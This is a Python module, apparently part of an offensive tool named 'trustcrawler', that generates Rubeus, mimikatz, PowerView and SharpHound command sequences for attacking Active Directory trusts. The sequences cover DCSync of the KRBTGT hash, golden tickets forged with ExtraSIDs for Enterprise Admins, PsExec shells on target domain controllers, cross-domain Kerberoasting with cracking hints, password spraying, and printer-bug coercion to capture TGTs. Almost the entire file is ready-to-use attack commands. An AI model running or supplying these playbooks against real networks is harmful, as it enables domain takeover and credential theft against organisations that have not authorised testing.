"""Rubeus command templates for Windows toolset."""

from __future__ import annotations

from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from trustcrawler.analyser.models import Trust


def extrasids_golden(trust: Trust) -> list[dict]:
    """ExtraSIDs golden ticket via Rubeus."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync KRBTGT hash from {source}",
            "prereq": f"Domain Admin on {source}",
            "command": (
                f"# From a DA context on {source}:\n"
                f"Rubeus.exe dump /service:krbtgt /nowrap"
            ),
            "notes": [
                "Or use mimikatz: lsadump::dcsync /domain:{} /user:krbtgt".format(source),
            ],
        },
        {
            "step": 2,
            "title": "Forge golden ticket with ExtraSIDs",
            "command": (
                f"Rubeus.exe golden /rc4:<KRBTGT_HASH>"
                f" /domain:{source}"
                f" /sid:<{source.upper()}-SID>"
                f" /sids:{target_sid}-519"
                f" /user:Administrator /ptt"
            ),
            "notes": [
                f"The /sids value targets Enterprise Admins of {target}.",
                "If AES is required: use /aes256:<AES_KEY> instead of /rc4.",
                "/ptt injects the ticket into the current session.",
            ],
        },
        {
            "step": 3,
            "title": "Access the target domain",
            "prereq": "Ticket injected via /ptt",
            "command": (
                f"# Verify access:\n"
                f"dir \\\\{target.split('.')[0]}-dc.{target}\\c$\n"
                f"\n"
                f"# Or get a shell:\n"
                f"PsExec.exe \\\\{target.split('.')[0]}-dc.{target} cmd.exe"
            ),
        },
    ]


def sid_history(trust: Trust) -> list[dict]:
    """SID history injection via Rubeus."""
    source = trust.source_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": "Forge ticket with SID history",
            "command": (
                f"Rubeus.exe golden /rc4:<KRBTGT_HASH>"
                f" /domain:{source}"
                f" /sid:<{source.upper()}-SID>"
                f" /sids:{target_sid}-519"
                f" /user:Administrator /ptt"
            ),
            "notes": [
                "Same technique as ExtraSIDs golden ticket.",
            ],
        },
    ]


def cross_kerberoast(trust: Trust) -> list[dict]:
    """Cross-trust Kerberoasting via Rubeus.

    Simple 'Rubeus kerberoast /domain:target' fails because the cross-domain
    LDAP bind breaks (even with /server:IP). Need /creduser + /credpassword
    for the LDAP enumeration, or target specific SPNs directly.
    """
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    # Build SPN list from collected data
    spn_lines = ""
    if hasattr(trust, "spn_targets") and trust.spn_targets:
        for spn in trust.spn_targets:
            spn_lines += f"#   {spn.spn}  ({spn.samaccountname})\n"

    steps = [
        {
            "step": 1,
            "title": f"Kerberoast {target} with explicit credentials",
            "command": (
                f"Rubeus.exe kerberoast /domain:{target}"
                f" /creduser:{source.split('.')[0].upper()}\\USER"
                f" /credpassword:PASSWORD"
                f" /nowrap"
            ),
            "notes": [
                "Explicit /creduser + /credpassword needed for cross-domain LDAP bind.",
                f"Without these, Rubeus fails with 'operations error' querying {target}.",
                "Crack with hashcat -m 13100 (RC4) or -m 19700 (AES).",
            ],
        },
    ]

    # If we have specific SPNs, add a targeted fallback
    if hasattr(trust, "spn_targets") and trust.spn_targets:
        # Build account name mapping for hash fixup note
        fixup_lines = ""
        for spn in trust.spn_targets:
            fixup_lines += (
                f"#   Replace $USER$DOMAIN with "
                f"${spn.samaccountname}${target} for {spn.spn}\n"
            )

        steps.append({
            "step": 2,
            "title": "Alternative: target specific SPNs directly",
            "command": (
                f"Rubeus.exe kerberoast"
                f" /spn:{trust.spn_targets[0].spn}"
                f" /domain:{target} /nowrap"
            ),
            "notes": [
                "Skips LDAP enumeration — requests TGS directly via inter-realm referral.",
                "Requires a TGT in the current session. If you get 'No credentials "
                "are available', first run:\n"
                f"  Rubeus.exe asktgt /user:USER /domain:{source} "
                f"/aes256:<AES_KEY> /ptt",
                "Run once per SPN. Discovered SPNs:\n" + spn_lines,
                "IMPORTANT: /spn: mode skips LDAP so Rubeus outputs $USER$DOMAIN as\n"
                "placeholders in the hash. Fix before cracking (hashcat -m 19700):\n"
                + fixup_lines,
            ],
        })

    return steps


def foreign_membership(trust: Trust) -> list[dict]:
    """Foreign group membership enumeration via PowerView."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate foreign group members in {target}",
            "command": (
                f"# PowerView:\n"
                f"Get-DomainForeignGroupMember -Domain {target}\n"
                f"\n"
                f"# Or enumerate ForeignSecurityPrincipals directly:\n"
                f"Get-DomainObject -SearchBase 'CN=ForeignSecurityPrincipals,"
                f"DC={',DC='.join(target.split('.'))}' -Domain {target}"
            ),
        },
    ]


def tgt_delegation(trust: Trust) -> list[dict]:
    """TGT delegation abuse via Rubeus."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Find unconstrained delegation in {target}",
            "command": (
                f"# PowerView:\n"
                f"Get-DomainComputer -Unconstrained -Domain {target}\n"
                f"\n"
                f"# Or ADModule:\n"
                f"Get-ADComputer -Filter {{TrustedForDelegation -eq $true}}"
                f" -Server {target}"
            ),
        },
        {
            "step": 2,
            "title": "Monitor for incoming TGTs",
            "prereq": "Control of an unconstrained delegation server",
            "command": (
                f"Rubeus.exe monitor /interval:5 /filteruser:DC$\n"
                f"\n"
                f"# Coerce auth from target DC:\n"
                f"SpoolSample.exe <TARGET-DC> <UNCONSTRAINED-SERVER>"
            ),
        },
    ]


def password_reuse(trust: Trust) -> list[dict]:
    """Cross-trust password reuse testing commands (Windows)."""
    target = trust.target_domain.lower()

    # Build account list
    acct_lines = ""
    if hasattr(trust, "shared_accounts") and trust.shared_accounts:
        for acct in trust.shared_accounts[:10]:
            acct_lines += f"#   {acct.samaccountname}\n"
        if len(trust.shared_accounts) > 10:
            acct_lines += f"#   ... +{len(trust.shared_accounts) - 10} more\n"

    return [
        {
            "step": 1,
            "title": f"Test credential reuse against {target}",
            "command": (
                f"# Spray matching accounts with known credentials:\n"
                f"Rubeus.exe asktgt /user:USERNAME /domain:{target}"
                f" /password:PASSWORD /ptt"
            ),
            "notes": [
                "If the user reused their password, the TGT request succeeds.",
                "Matching accounts:\n" + acct_lines,
            ],
        },
        {
            "step": 2,
            "title": "Alternative: test with NT hash",
            "command": (
                f"Rubeus.exe asktgt /user:USERNAME /domain:{target}"
                f" /rc4:NTHASH /ptt"
            ),
            "notes": [
                "Use /aes256: instead of /rc4: if the target DC rejects RC4.",
            ],
        },
    ]


def bloodhound_collect(trust: Trust) -> list[dict]:
    """Cross-trust BloodHound collection via SharpHound."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Collect BloodHound data from {target}",
            "command": (
                f"SharpHound.exe -d {target} -c All --outputprefix {target.split('.')[0]}"
            ),
            "notes": [
                "The -d flag targets a specific domain for collection.",
                "Run from a domain-joined machine with a user context that has cross-trust auth.",
                "If running as SYSTEM, first inject a TGT or use make_token/runas.",
                "Collects users, groups, computers, sessions, ACLs, GPOs, trusts.",
            ],
        },
        {
            "step": 2,
            "title": "Alternative: search the entire forest",
            "command": (
                f"SharpHound.exe -d {target} -c All --searchforest"
            ),
            "notes": [
                "--searchforest expands collection to the target's entire forest.",
                "Useful when the target domain has child domains you also want.",
            ],
        },
    ]


RUBEUS_COMMANDS = {
    "extrasids_golden": extrasids_golden,
    "sid_history": sid_history,
    "cross_kerberoast": cross_kerberoast,
    "foreign_membership": foreign_membership,
    "tgt_delegation": tgt_delegation,
    "bloodhound_collect": bloodhound_collect,
    "password_reuse": password_reuse,
}
